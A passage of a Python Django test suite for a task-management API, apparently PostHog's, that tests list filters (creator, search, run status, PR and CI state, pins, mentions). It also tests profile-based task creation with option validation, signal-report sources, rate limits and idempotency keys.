    def test_deleted_task_not_retrievable(self):
        task = self.create_task("Deleted Task")
        task.soft_delete()

        response = self.client.get(f"/api/projects/@current/tasks/{task.id}/")
        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)

    @parameterized.expand(
        [
            # Tasks are creator-scoped: a user can only ever see their own tasks
            # plus legacy tasks without a creator. The `created_by` filter narrows
            # within that visible set; it cannot widen it to other users' tasks.
            ("self_user", "self", [0]),
            ("other_user", "other", []),
            ("no_filter", None, [0, 2]),
        ]
    )
    def test_filter_by_created_by(self, _name, filter_user, expected_indices):
        other_user = User.objects.create_user(email="other@example.com", first_name="Other", password="password")
        self.organization.members.add(other_user)

        users = {"self": self.user, "other": other_user, None: None}

        tasks = [
            Task.objects.create(
                team=self.team,
                title="My Task",
                description="Description",
                origin_product=Task.OriginProduct.USER_CREATED,
                created_by=self.user,
            ),
            Task.objects.create(
                team=self.team,
                title="Other Task",
                description="Description",
                origin_product=Task.OriginProduct.USER_CREATED,
                created_by=other_user,
            ),
            Task.objects.create(
                team=self.team,
                title="No Creator Task",
                description="Description",
                origin_product=Task.OriginProduct.USER_CREATED,
                created_by=None,
            ),
        ]

        url = "/api/projects/@current/tasks/"
        if filter_user is not None:
            user = users[filter_user]
            assert user is not None
            url += f"?created_by={user.id}"

        response = self.client.get(url)
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        data = response.json()
        task_ids = [t["id"] for t in data["results"]]
        expected_task_ids = [str(tasks[i].id) for i in expected_indices]

        self.assertEqual(len(task_ids), len(expected_task_ids))
        for expected_id in expected_task_ids:
            self.assertIn(expected_id, task_ids)

    @parameterized.expand(
        [
            # (name, search_value, expected_task_indices)
            ("matches_title_substring", "login", [0]),
            ("matches_title_case_insensitive", "LOGIN", [0]),
            ("matches_description_substring", "regression", [1]),
            ("matches_both_title_and_description", "bug", [1, 2]),
            ("matches_task_number", "2", [2]),
            ("matches_slug_style_input", "TSK-1", [1]),
            ("no_match_returns_empty", "zzzzz", []),
            ("whitespace_is_trimmed", "   login   ", [0]),
            ("empty_string_is_ignored", "", [0, 1, 2]),
        ]
    )
    def test_filter_by_search(self, _name, search_value, expected_indices):
        tasks = []
        # Pin task_number explicitly so the "matches_task_number" and "matches_slug_style_input"
        # cases don't silently break if anything in setup were to bump the per-team counter.
        titles_descriptions_and_numbers = [
            ("Fix login flow", "Users cannot sign in on mobile", 0),
            ("Ship new feature", "Roll out regression-proof bug fix", 1),
            ("Cleanup", "Addresses a latent bug in the parser", 2),
        ]
        for title, description, task_number in titles_descriptions_and_numbers:
            tasks.append(
                Task.objects.create(
                    team=self.team,
                    title=title,
                    description=description,
                    origin_product=Task.OriginProduct.USER_CREATED,
                    created_by=self.user,
                    task_number=task_number,
                )
            )

        url = "/api/projects/@current/tasks/"
        if search_value is not None:
            url += f"?search={quote(search_value)}"

        response = self.client.get(url)
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        data = response.json()
        task_ids = {t["id"] for t in data["results"]}
        expected_task_ids = {str(tasks[i].id) for i in expected_indices}
        self.assertEqual(task_ids, expected_task_ids)

    @parameterized.expand(
        [
            # (name, status_value, expected_task_indices)
            ("in_progress_latest_only", TaskRun.Status.IN_PROGRESS, [0]),
            ("completed_latest_only", TaskRun.Status.COMPLETED, [1]),
            ("failed_matches_nothing_here", TaskRun.Status.FAILED, []),
            ("queued_matches_task_with_single_queued_run", TaskRun.Status.QUEUED, [2]),
        ]
    )
    def test_filter_by_status(self, _name, status_value, expected_indices):
        # Explicit timestamps avoid flaky ordering when two runs share the same
        # default `created_at=now()` microsecond on fast machines.
        base_time = django_timezone.now()

        # Task 0: earlier completed run, newer in_progress run — latest = in_progress
        task_in_progress = self.create_task("Task 0")
        TaskRun.objects.create(
            task=task_in_progress,
            team=self.team,
            status=TaskRun.Status.COMPLETED,
            created_at=base_time,
        )
        TaskRun.objects.create(
            task=task_in_progress,
            team=self.team,
            status=TaskRun.Status.IN_PROGRESS,
            created_at=base_time + timedelta(seconds=1),
        )

        # Task 1: single completed run — latest = completed
        task_completed = self.create_task("Task 1")
        TaskRun.objects.create(task=task_completed, team=self.team, status=TaskRun.Status.COMPLETED)

        # Task 2: single queued run — latest = queued
        task_queued = self.create_task("Task 2")
        TaskRun.objects.create(task=task_queued, team=self.team, status=TaskRun.Status.QUEUED)

        # Task 3: no runs — should never match any status filter
        self.create_task("Task 3")

        tasks = [task_in_progress, task_completed, task_queued]

        response = self.client.get(f"/api/projects/@current/tasks/?status={status_value}")
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        data = response.json()
        task_ids = {t["id"] for t in data["results"]}
        expected_task_ids = {str(tasks[i].id) for i in expected_indices}
        self.assertEqual(task_ids, expected_task_ids)

    def test_filter_by_status_rejects_unknown_value(self):
        response = self.client.get("/api/projects/@current/tasks/?status=not_a_real_status")
        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)

    @parameterized.expand([("running", ["running"]), ("idle", ["idle"]), ("done", [])])
    def test_filter_by_task_status(self, task_status: str, expected: list[str]) -> None:
        for value in ("queued", "running", "idle"):
            task = self.create_task(value)
            Task.objects.filter(pk=task.pk).update(status=value, status_reason=None)

        response = self.client.get(f"/api/projects/@current/tasks/?task_status={task_status}")

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(
            [(row["title"], row["status"]) for row in response.json()["results"]],
            [(title, title) for title in expected],
        )

    def test_filter_by_pr_state(self):
        open_pr = self.create_task("Open PR task")
        TaskRun.objects.create(
            task=open_pr,
            team=self.team,
            status=TaskRun.Status.COMPLETED,
            output={"pr_url": "https://github.com/posthog/posthog/pull/1", "pr_state": "open"},
        )

        merged_pr = self.create_task("Merged PR task")
        TaskRun.objects.create(
            task=merged_pr,
            team=self.team,
            status=TaskRun.Status.COMPLETED,
            output={"pr_url": "https://github.com/posthog/posthog/pull/2", "pr_state": "merged"},
        )

        # A run merged before pr_state existed carries only the legacy flag.
        legacy_merged = self.create_task("Legacy merged task")
        TaskRun.objects.create(
            task=legacy_merged,
            team=self.team,
            status=TaskRun.Status.COMPLETED,
            output={"pr_url": "https://github.com/posthog/posthog/pull/3", "pr_merged": True},
        )

        no_pr = self.create_task("No PR task")
        TaskRun.objects.create(task=no_pr, team=self.team, status=TaskRun.Status.COMPLETED)

        response = self.client.get("/api/projects/@current/tasks/?pr_state=open")
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual({t["id"] for t in response.json()["results"]}, {str(open_pr.id)})

        response = self.client.get("/api/projects/@current/tasks/?pr_state=merged")
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(
            {t["id"] for t in response.json()["results"]},
            {str(merged_pr.id), str(legacy_merged.id)},
        )

    def test_filter_by_ci_status(self):
        failing = self.create_task("Failing CI task")
        TaskRun.objects.create(
            task=failing,
            team=self.team,
            status=TaskRun.Status.COMPLETED,
            output={"pr_url": "https://github.com/posthog/posthog/pull/1", "ci_status": "failing"},
        )

        passing = self.create_task("Passing CI task")
        TaskRun.objects.create(
            task=passing,
            team=self.team,
            status=TaskRun.Status.COMPLETED,
            output={"pr_url": "https://github.com/posthog/posthog/pull/2", "ci_status": "passing"},
        )

        no_ci = self.create_task("No CI task")
        TaskRun.objects.create(task=no_ci, team=self.team, status=TaskRun.Status.COMPLETED)

        response = self.client.get("/api/projects/@current/tasks/?ci_status=failing")
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual({t["id"] for t in response.json()["results"]}, {str(failing.id)})

    @parameterized.expand([("pr_state",), ("ci_status",)])
    def test_filter_by_pr_ci_rejects_unknown_value(self, param):
        response = self.client.get(f"/api/projects/@current/tasks/?{param}=sideways")
        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)

    def test_filter_by_pinned_returns_only_own_pins(self):
        other_user = User.objects.create_user(email="pinner@example.com", first_name="Pinner", password="password")
        self.organization.members.add(other_user)

        mine = self.create_task("My pinned task")
        TaskPin.objects.create(user=self.user, task=mine)

        theirs = self.create_task("Their pinned task")
        TaskPin.objects.create(user=other_user, task=theirs)

        self.create_task("Unpinned task")

        response = self.client.get("/api/projects/@current/tasks/?pinned=true")
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual({t["id"] for t in response.json()["results"]}, {str(mine.id)})

    def test_filter_by_commented_by_counts_human_comments_only(self):
        commented = self.create_task("Commented task")
        TaskThreadMessage.objects.for_team(self.team.id).create(
            team=self.team, task=commented, author=self.user, content="looks good"
        )

        agent_only = self.create_task("Agent-comment task")
        TaskThreadMessage.objects.for_team(self.team.id).create(
            team=self.team,
            task=agent_only,
            author=self.user,
            author_kind=TaskThreadMessage.AuthorKind.AGENT,
            content="turn complete",
        )

        self.create_task("Silent task")

        response = self.client.get(f"/api/projects/@current/tasks/?commented_by={self.user.id}")
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual({t["id"] for t in response.json()["results"]}, {str(commented.id)})

    def test_filter_by_mentions(self):
        mentioned = self.create_task("Mentioned task")
        message = TaskThreadMessage.objects.for_team(self.team.id).create(
            team=self.team, task=mentioned, author=self.user, content="cc @me"
        )
        TaskThreadMessageMention.objects.for_team(self.team.id).create(
            team=self.team, message=message, task=mentioned, mentioned_user=self.user
        )

        # A legacy turn_complete mention row must not surface the task.
        legacy = self.create_task("Legacy mention task")
        legacy_message = TaskThreadMessage.objects.for_team(self.team.id).create(
            team=self.team,
            task=legacy,
            author=self.user,
            author_kind=TaskThreadMessage.AuthorKind.AGENT,
            event="turn_complete",
            content="done",
        )
        TaskThreadMessageMention.objects.for_team(self.team.id).create(
            team=self.team, message=legacy_message, task=legacy, mentioned_user=self.user
        )

        self.create_task("Unmentioned task")

        response = self.client.get(f"/api/projects/@current/tasks/?mentions={self.user.id}")
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual({t["id"] for t in response.json()["results"]}, {str(mentioned.id)})

    def test_filter_by_pr_state_uses_the_latest_run_that_opened_a_pr(self):
        """A resume doesn't drop the task's PR, so the filter reads the run that opened it.

        The task response inherits that PR onto `latest_run.output` (see `_inherited_pr_fields`),
        so anchoring this filter on the newest run instead would make `?pr_state=open` disagree
        with the `latest_run` the same endpoint returns for the same task.
        """
        base_time = django_timezone.now()

        task = self.create_task("Task with mixed PR runs")
        TaskRun.objects.create(
            task=task,
            team=self.team,
            status=TaskRun.Status.COMPLETED,
            created_at=base_time,
            output={"pr_url": "https://github.com/posthog/posthog/pull/1", "pr_state": "open"},
        )
        TaskRun.objects.create(
            task=task,
            team=self.team,
            status=TaskRun.Status.IN_PROGRESS,
            created_at=base_time + timedelta(seconds=1),
        )
        self.create_task("Task that never opened a PR")

        response = self.client.get("/api/projects/@current/tasks/?pr_state=open")
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual([t["id"] for t in response.json()["results"]], [str(task.id)])

    def test_filter_by_pr_state_prefers_the_newer_of_two_prs(self):
        """Two runs with their own PRs: the newer one's state is the task's."""
        base_time = datetime(2026, 1, 1, tzinfo=UTC)

        task = self.create_task("Task with two PRs")
        TaskRun.objects.create(
            task=task,
            team=self.team,
            status=TaskRun.Status.COMPLETED,
            created_at=base_time,
            output={"pr_url": "https://github.com/posthog/posthog/pull/1", "pr_state": "open"},
        )
        TaskRun.objects.create(
            task=task,
            team=self.team,
            status=TaskRun.Status.COMPLETED,
            created_at=base_time + timedelta(seconds=1),
            output={"pr_url": "https://github.com/posthog/posthog/pull/2", "pr_state": "closed"},
        )

        self.assertEqual(self.client.get("/api/projects/@current/tasks/?pr_state=open").json()["results"], [])
        closed = self.client.get("/api/projects/@current/tasks/?pr_state=closed")
        self.assertEqual([t["id"] for t in closed.json()["results"]], [str(task.id)])

    def test_filter_by_status_uses_latest_run_not_any_run(self):
        """A task whose latest run is in_progress must not match status=completed, even if an older run completed."""
        base_time = django_timezone.now()

        task = self.create_task("Task with mixed runs")
        TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.COMPLETED, created_at=base_time)
        TaskRun.objects.create(
            task=task,
            team=self.team,
            status=TaskRun.Status.IN_PROGRESS,
            created_at=base_time + timedelta(seconds=1),
        )

        response = self.client.get(f"/api/projects/@current/tasks/?status={TaskRun.Status.COMPLETED}")
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(response.json()["results"], [])

    def test_filter_combines_search_and_status(self):
        matching = self.create_task("Payments bug")
        TaskRun.objects.create(task=matching, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        wrong_status = self.create_task("Payments crash")
        TaskRun.objects.create(task=wrong_status, team=self.team, status=TaskRun.Status.COMPLETED)

        wrong_search = self.create_task("Other issue")
        TaskRun.objects.create(task=wrong_search, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        response = self.client.get(f"/api/projects/@current/tasks/?search=payments&status={TaskRun.Status.IN_PROGRESS}")
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        data = response.json()
        self.assertEqual([t["id"] for t in data["results"]], [str(matching.id)])

    def test_filter_combines_all_filters(self):
        other_user = User.objects.create_user(email="other@example.com", first_name="Other", password="password")
        self.organization.members.add(other_user)

        matching = Task.objects.create(
            team=self.team,
            title="Fix login flow",
            description="Payments login regression",
            origin_product=Task.OriginProduct.USER_CREATED,
            repository="posthog/posthog",
            created_by=self.user,
        )
        TaskRun.objects.create(task=matching, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        # Same content but wrong repository.
        Task.objects.create(
            team=self.team,
            title="Fix login flow elsewhere",
            description="Payments login regression",
            origin_product=Task.OriginProduct.USER_CREATED,
            repository="other/repo",
            created_by=self.user,
        )

        # Same repo and content but wrong creator.
        Task.objects.create(
            team=self.team,
            title="Fix login flow",
            description="Payments login regression",
            origin_product=Task.OriginProduct.USER_CREATED,
            repository="posthog/posthog",
            created_by=other_user,
        )

        # Same creator/repo/content but wrong latest run status.
        wrong_status = Task.objects.create(
            team=self.team,
            title="Fix login flow",
            description="Payments login regression",
            origin_product=Task.OriginProduct.USER_CREATED,
            repository="posthog/posthog",
            created_by=self.user,
        )
        TaskRun.objects.create(task=wrong_status, team=self.team, status=TaskRun.Status.COMPLETED)

        response = self.client.get(
            "/api/projects/@current/tasks/"
            f"?search=login&repository=posthog/posthog&created_by={self.user.id}"
            f"&status={TaskRun.Status.IN_PROGRESS}"
        )
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        data = response.json()
        self.assertEqual([t["id"] for t in data["results"]], [str(matching.id)])

    def test_filters_survive_large_result_sets(self):
        """Regression test: filters must apply at the DB level, not after pagination truncates the page."""
        other_user = User.objects.create_user(email="other@example.com", first_name="Other", password="password")
        self.organization.members.add(other_user)

        # The task we care about — created first, so it ends up older than the noise below
        # and would fall outside a naive "top N by created_at" slice.
        needle = Task.objects.create(
            team=self.team,
            title="Needle task",
            description="Find me",
            origin_product=Task.OriginProduct.USER_CREATED,
            created_by=self.user,
        )

        # Pile of newer tasks created by someone else to push the needle below the default page.
        bulk = [
            Task(
                team=self.team,
                title=f"Noise {i}",
                description="...",
                origin_product=Task.OriginProduct.USER_CREATED,
                created_by=other_user,
            )
            for i in range(150)
        ]
        for task in bulk:
            task.save()

        response = self.client.get(f"/api/projects/@current/tasks/?created_by={self.user.id}")
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        data = response.json()

        returned_ids = [t["id"] for t in data["results"]]
        self.assertIn(str(needle.id), returned_ids)


PUBLIC_PROFILE = replace(
    BUSINESS_KNOWLEDGE,
    key="test.public",
    origin_product="user_created",
    public=True,
    public_options=frozenset({"runtime", "model", "output_schema", "repositories"}),
    listed=True,
    api_visible=True,
    runtimes=("acp", "pi"),
)
PRIVATE_PROFILE = replace(PUBLIC_PROFILE, key="test.private", public=False)
RESERVED_ORIGIN_PROFILE = replace(PUBLIC_PROFILE, key="test.reserved", origin_product="slack")
ACP_ONLY_PROFILE = replace(PUBLIC_PROFILE, key="test.acp_only", runtimes=("acp",))
ACP_ONLY_ENFORCED_PROFILE = replace(
    ACP_ONLY_PROFILE, key="test.acp_only_enforced", enforced_checks=frozenset({ContractCheck.RUNTIMES})
)
REPORT_PROFILE = replace(PUBLIC_PROFILE, key="test.report", source_kind=SourceKind.SIGNAL_REPORT)
TEST_PUBLIC_PROFILES = {
    profile.key: profile
    for profile in (
        PUBLIC_PROFILE,
        PRIVATE_PROFILE,
        RESERVED_ORIGIN_PROFILE,
        ACP_ONLY_PROFILE,
        ACP_ONLY_ENFORCED_PROFILE,
        REPORT_PROFILE,
    )
}
UNKNOWN_SOURCE_ID = str(uuid.uuid4())


class TestTaskPublicCreateAPI(BaseTaskAPITest):
    def setUp(self) -> None:
        super().setUp()
        profiles = patch.dict("products.tasks.backend.facade.profiles._profiles", TEST_PUBLIC_PROFILES)
        profiles.start()
        self.addCleanup(profiles.stop)

    def _create(self, **payload: Any) -> Any:
        return self.client.post(
            "/api/projects/@current/tasks/",
            {"title": "Public task", "description": "Do the work", **payload},
            format="json",
        )

    @parameterized.expand(
        [
            ("profile_only", {"profile": "test.public"}, Task.Runtime.ACP, None),
            (
                "options",
                {"profile": "test.public", "options": {"runtime": "pi", "output_schema": {"type": "object"}}},
                Task.Runtime.PI,
                {"type": "object"},
            ),
            (
                "origin_matching_the_profile",
                {"profile": "test.public", "origin_product": "user_created"},
                Task.Runtime.ACP,
                None,
            ),
            (
                "runtime_outside_the_profile_in_log_mode",
                {"profile": "test.acp_only", "options": {"runtime": "pi"}},
                Task.Runtime.PI,
                None,
            ),
        ]
    )
    def test_create_with_a_public_profile_stores_the_profile_and_options(
        self, _name: str, payload: dict[str, Any], runtime: Task.Runtime, json_schema: dict | None
    ) -> None:
        response = self._create(**payload)

        self.assertEqual(response.status_code, status.HTTP_201_CREATED, response.json())
        task = Task.objects.get(id=response.json()["id"])
        self.assertEqual(
            (task.profile, task.origin_product, task.internal, task.runtime, task.json_schema),
            (payload["profile"], "user_created", False, runtime, json_schema),
        )
        self.assertEqual(task.options is None, "options" not in payload)

    def test_options_repositories_apply_like_the_top_level_field(self) -> None:
        integration = Integration.objects.create(
            team=self.team,
            kind="github",
            integration_id="123",
            repository_cache=[{"id": 1, "name": "posthog", "full_name": "posthog/posthog"}],
            repository_cache_updated_at=django_timezone.now(),
        )

        response = self._create(
            profile="test.public",
            github_integration=integration.id,
            options={"repositories": [{"name": "PostHog/PostHog"}]},
        )

        self.assertEqual(response.status_code, status.HTTP_201_CREATED, response.json())
        task = Task.objects.get(id=response.json()["id"])
        self.assertEqual(task.repositories, ["posthog/posthog"])
        self.assertEqual(
            (task.options or {}).get("repositories"), [{"name": "posthog/posthog", "initial_branch": None}]
        )

    @parameterized.expand(
        [
            ("omitted", {}, ["posthog/posthog"], True),
            ("empty", {"repositories": []}, [], False),
        ]
    )
    def test_an_empty_repositories_option_stops_the_task_inheriting_the_channel_repositories(
        self, _name: str, options: dict[str, Any], repositories: list[str], gets_integration: bool
    ) -> None:
        integration = Integration.objects.create(team=self.team, kind="github", integration_id="1", config={})
        channel = Channel.objects.unscoped().create(
            team=self.team, name="growth", repositories=["posthog/posthog"], github_integration=integration
        )

        response = self._create(profile="test.public", channel=str(channel.id), options=options)

        self.assertEqual(response.status_code, status.HTTP_201_CREATED, response.json())
        task = Task.objects.get(id=response.json()["id"])
        self.assertEqual(
            (task.repositories, task.github_integration_id),
            (repositories, integration.id if gets_integration else None),
        )

    @patch("products.tasks.backend.presentation.views.api._is_internal_debug_team", return_value=True)
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_create_with_a_public_profile_can_start_the_first_run(self, _mock_workflow, _mock_internal_team) -> None:
        response = self._create(
            profile="test.public", start_run=True, options={"model": "claude-sonnet-5", "runtime": "acp"}
        )

        self.assertEqual(response.status_code, status.HTTP_201_CREATED, response.json())
        task = Task.objects.get(id=response.json()["id"])
        self.assertEqual(task.profile, "test.public")
        self.assertEqual(task.runs.get().state["model"], "claude-sonnet-5")

    @parameterized.expand(
        [
            ("unknown_profile", {"profile": "test.unknown"}, "profile"),
            ("profile_that_is_not_public", {"profile": "test.private"}, "profile"),
            ("profile_on_a_reserved_origin", {"profile": "test.reserved"}, "profile"),
            (
                "origin_that_does_not_match",
                {"profile": "test.public", "origin_product": "error_tracking"},
                "origin_product",
            ),
            ("options_without_a_profile", {"options": {"model": "claude-sonnet-5"}}, "options"),
            ("source_without_a_profile", {"source": {"kind": "signal_report", "id": UNKNOWN_SOURCE_ID}}, "source"),
            ("key_without_a_profile", {"idempotency_key": "abc"}, "idempotency_key"),
            (
                "option_outside_the_public_options",
                {"profile": "test.public", "options": {"auto_publish": True}},
                "options",
            ),
            (
                "some_options_outside_the_public_options",
                {"profile": "test.public", "options": {"runtime": "pi", "auto_publish": True}},
                "options",
            ),
            (
                "option_the_endpoint_does_not_take",
                {"profile": "test.public", "options": {"idle_minutes": 5}},
                "options__idle_minutes",
            ),
            (
                "run_option_without_start_run",
                {"profile": "test.public", "options": {"model": "claude-sonnet-5"}},
                "options",
            ),
            (
                "some_run_options_without_start_run",
                {"profile": "test.public", "options": {"runtime": "pi", "model": "claude-sonnet-5"}},
                "options",
            ),
            (
                "initial_branch_without_start_run",
                {
                    "profile": "test.public",
                    "options": {"repositories": [{"name": "posthog/posthog", "initial_branch": "main"}]},
                },
                "options",
            ),
            (
                "option_repeated_at_the_top_level",
                {"profile": "test.public", "runtime": "pi", "options": {"runtime": "pi"}},
                "options",
            ),
            (
                "repositories_repeated_at_the_top_level",
                {
                    "profile": "test.public",
                    "repository": "posthog/posthog",
                    "options": {"repositories": [{"name": "posthog/code"}]},
                },
                "options",
            ),
            (
                "runtime_outside_the_profile_when_enforced",
                {"profile": "test.acp_only_enforced", "options": {"runtime": "pi"}},
                "options",
            ),
            (
                "source_the_profile_does_not_take",
                {"profile": "test.public", "source": {"kind": "hog_flow", "id": UNKNOWN_SOURCE_ID}},
                "source",
            ),
            ("source_the_profile_needs", {"profile": "test.report"}, "source"),
            (
                "source_of_another_kind",
                {"profile": "test.report", "source": {"kind": "hog_flow", "id": UNKNOWN_SOURCE_ID}},
                "source",
            ),
            (
                "source_that_does_not_exist",
                {"profile": "test.report", "source": {"kind": "signal_report", "id": UNKNOWN_SOURCE_ID}},
                "source",
            ),
            (
                "source_with_a_malformed_id",
                {"profile": "test.report", "source": {"kind": "signal_report", "id": "not-an-id"}},
                "source",
            ),
        ]
    )
    def test_create_refuses_a_request_the_profile_does_not_allow(
        self, _name: str, payload: dict[str, Any], attr: str
    ) -> None:
        response = self._create(**payload)

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST, response.json())
        self.assertEqual(response.json()["attr"], attr)
        self.assertFalse(Task.objects.filter(team=self.team).exists())

    @parameterized.expand(
        [("in_this_team", False, status.HTTP_201_CREATED), ("in_another_team", True, status.HTTP_400_BAD_REQUEST)]
    )
    def test_create_checks_that_the_source_belongs_to_the_team(
        self, _name: str, other_team: bool, expected: int
    ) -> None:
        from products.signals.backend.models import SignalReport

        owner = Team.objects.create(organization=self.organization, name="Other team") if other_team else self.team
        report = SignalReport.objects.create(team=owner)

        response = self._create(profile="test.report", source={"kind": "signal_report", "id": str(report.id)})

        self.assertEqual(response.status_code, expected, response.json())
        if expected == status.HTTP_201_CREATED:
            task = Task.objects.get(id=response.json()["id"])
            self.assertEqual(
                (task.source_kind, task.source_id, task.signal_report_id), ("signal_report", str(report.id), report.id)
            )

    def test_create_from_a_signal_report_profile_takes_the_source_as_the_report(self) -> None:
        from products.signals.backend.models import SignalReport
        from products.signals.backend.task_run_artefacts import TASK_RUN_TYPE_IMPLEMENTATION, signals_task_ids

        report = SignalReport.objects.create(team=self.team)

        with patch(
            "products.tasks.backend.logic.repo_selection.cascade.cascade_select_repository", return_value="acme/web"
        ):
            response = self._create(profile="signals.inbox", source={"kind": "signal_report", "id": str(report.id)})

        self.assertEqual(response.status_code, status.HTTP_201_CREATED, response.json())
        task = Task.objects.get(id=response.json()["id"])
        self.assertEqual(
            (
                task.profile,
                task.origin_product,
                task.signal_report_id,
                task.source_kind,
                task.source_id,
                task.repository,
            ),
            ("signals.inbox", "signal_report", report.id, "signal_report", str(report.id), "acme/web"),
        )
        self.assertEqual(signals_task_ids(report_id=str(report.id), type=TASK_RUN_TYPE_IMPLEMENTATION), [str(task.id)])

    def test_a_signal_report_profile_counts_against_the_report_task_limit(self) -> None:
        from products.signals.backend.facade.testing import report_task_run_limits_payload
        from products.signals.backend.models import SignalReport

        reports = [SignalReport.objects.create(team=self.team) for _ in range(3)]

        with (
            patch(
                "products.tasks.backend.logic.repo_selection.cascade.cascade_select_repository",
                return_value="acme/web",
            ),
            report_task_run_limits_payload({"default": {"per_hour": 1}, "teams": {str(self.team.id): {"per_hour": 2}}}),
        ):
            responses = [
                self._create(profile="signals.inbox", source={"kind": "signal_report", "id": str(report.id)})
                for report in reports
            ]

        self.assertEqual(
            [response.status_code for response in responses],
            [status.HTTP_201_CREATED, status.HTTP_201_CREATED, status.HTTP_429_TOO_MANY_REQUESTS],
        )
        self.assertTrue(
            responses[2].json()["detail"].startswith("You've reached your limit of 2 report runs an hour."),
            responses[2].json(),
        )

    def test_create_refuses_a_source_beside_a_signal_report(self) -> None:
        from products.signals.backend.models import SignalReport

        report = SignalReport.objects.create(team=self.team)

        response = self._create(
            profile="test.report",
            signal_report=str(report.id),
            source={"kind": "signal_report", "id": str(report.id)},
        )

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST, response.json())
        self.assertEqual(response.json()["attr"], "source")
        self.assertFalse(Task.objects.filter(team=self.team).exists())

    def test_repeating_a_create_returns_the_first_task(self) -> None:
        first = self._create(profile="test.public", idempotency_key="retry-1", options={"runtime": "pi"})
        second = self._create(profile="test.public", idempotency_key="retry-1", options={"runtime": "pi"})

        self.assertEqual((first.status_code, second.status_code), (status.HTTP_201_CREATED, status.HTTP_200_OK))
        self.assertEqual(first.json()["id"], second.json()["id"])
        self.assertEqual(Task.objects.filter(team=self.team).count(), 1)

    @parameterized.expand(
        [
            ("different_title", {"title": "Another title"}),
            ("different_options", {"options": {"runtime": "acp"}}),
            ("options_added", {"options": {"runtime": "pi", "model": "claude-sonnet-5"}}),
        ]
    )
    def test_reusing_a_key_with_a_different_body_is_refused(self, _name: str, changes: dict[str, Any]) -> None:
        first = self._create(profile="test.public", idempotency_key="retry-2", options={"runtime": "pi"})

        second = self._create(
            profile="test.public", idempotency_key="retry-2", **{"options": {"runtime": "pi"}, **changes}
        )

        self.assertEqual(first.status_code, status.HTTP_201_CREATED)
        self.assertEqual(second.status_code, status.HTTP_409_CONFLICT)
        self.assertEqual(second.json()["code"], "idempotency_key_reused")
        self.assertEqual(Task.objects.filter(team=self.team).count(), 1)

    @time_machine.travel("2026-09-18T12:00:00Z", tick=False)
    @patch("products.tasks.backend.presentation.views.api._is_internal_debug_team", return_value=True)
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_repeating_a_scheduled_create_after_its_time_returns_the_first_task(
        self, _mock_workflow, _mock_internal_team
    ) -> None:
        payload = {
            "profile": "test.public",
            "idempotency_key": "scheduled-1",
            "start_run": True,
            "scheduled_at": "2026-09-19T12:00:00Z",
        }
        first = self._create(**payload)

        with time_machine.travel("2026-09-20T12:00:00Z", tick=False):
            second = self._create(**payload)

        self.assertEqual((first.status_code, second.status_code), (status.HTTP_201_CREATED, status.HTTP_200_OK))
        self.assertEqual(first.json()["id"], second.json()["id"])
        self.assertEqual(Task.objects.get(id=first.json()["id"]).runs.count(), 1)

    @patch("products.tasks.backend.presentation.views.api._is_internal_debug_team", return_value=True)
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_repeating_a_create_whose_run_never_started_starts_the_run_once(
        self, _mock_workflow, _mock_internal_team
    ) -> None:
        payload = {"profile": "test.public", "idempotency_key": "lost-run", "start_run": True}
        with patch("products.tasks.backend.facade.api.run_task", side_effect=RuntimeError("worker died")):
            first = self._create(**payload)
        task = Task.objects.get(id=first.json()["id"])
        runs_after_first = task.runs.count()

        second = self._create(**payload)
        third = self._create(**payload)

        self.assertEqual(runs_after_first, 0)
        self.assertEqual(
            [response.status_code for response in (first, second, third)],
            [status.HTTP_201_CREATED, status.HTTP_200_OK, status.HTTP_200_OK],
        )
        self.assertEqual({response.json()["id"] for response in (first, second, third)}, {str(task.id)})
        self.assertEqual(task.runs.count(), 1)
        self.assertEqual(second.json()["latest_run"]["id"], str(task.runs.get().id))

    @parameterized.expand(
        [
            ("first_call", 0, 1),
            ("repeated_call", 0, 2),
            ("task_that_has_a_run", 1, 1),
        ]
    )
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_starting_a_missing_first_run_never_adds_a_second_run(
        self, _name: str, existing_runs: int, calls: int, _mock_workflow
    ) -> None:
        task = self.create_task(created_by=self.user)
        for _ in range(existing_runs):
            TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.QUEUED)
        detail = tasks_facade.get_task_detail(task.id, self.team.id, self.user.id)
        assert detail is not None

        for _ in range(calls):
            result = tasks_facade.start_missing_first_run(
                self.team.id, self.user.id, task=detail, run_data={"mode": "background"}
            )

        self.assertIsNone(result.error)
        self.assertIsNone(result.run_error)
        self.assertEqual(task.runs.count(), 1)

    def test_reusing_a_key_after_the_task_was_deleted_is_refused(self) -> None:
        first = self._create(profile="test.public", idempotency_key="retry-3")
        Task.objects.get(id=first.json()["id"]).soft_delete()

        second = self._create(profile="test.public", idempotency_key="retry-3")

        self.assertEqual(second.status_code, status.HTTP_409_CONFLICT)

    def test_reusing_a_key_after_the_task_was_handed_off_is_refused(self) -> None:
        recipient = self.create_organization_user("recipient")
        first = self._create(profile="test.public", idempotency_key="retry-4")
        handoff = self.client.post(
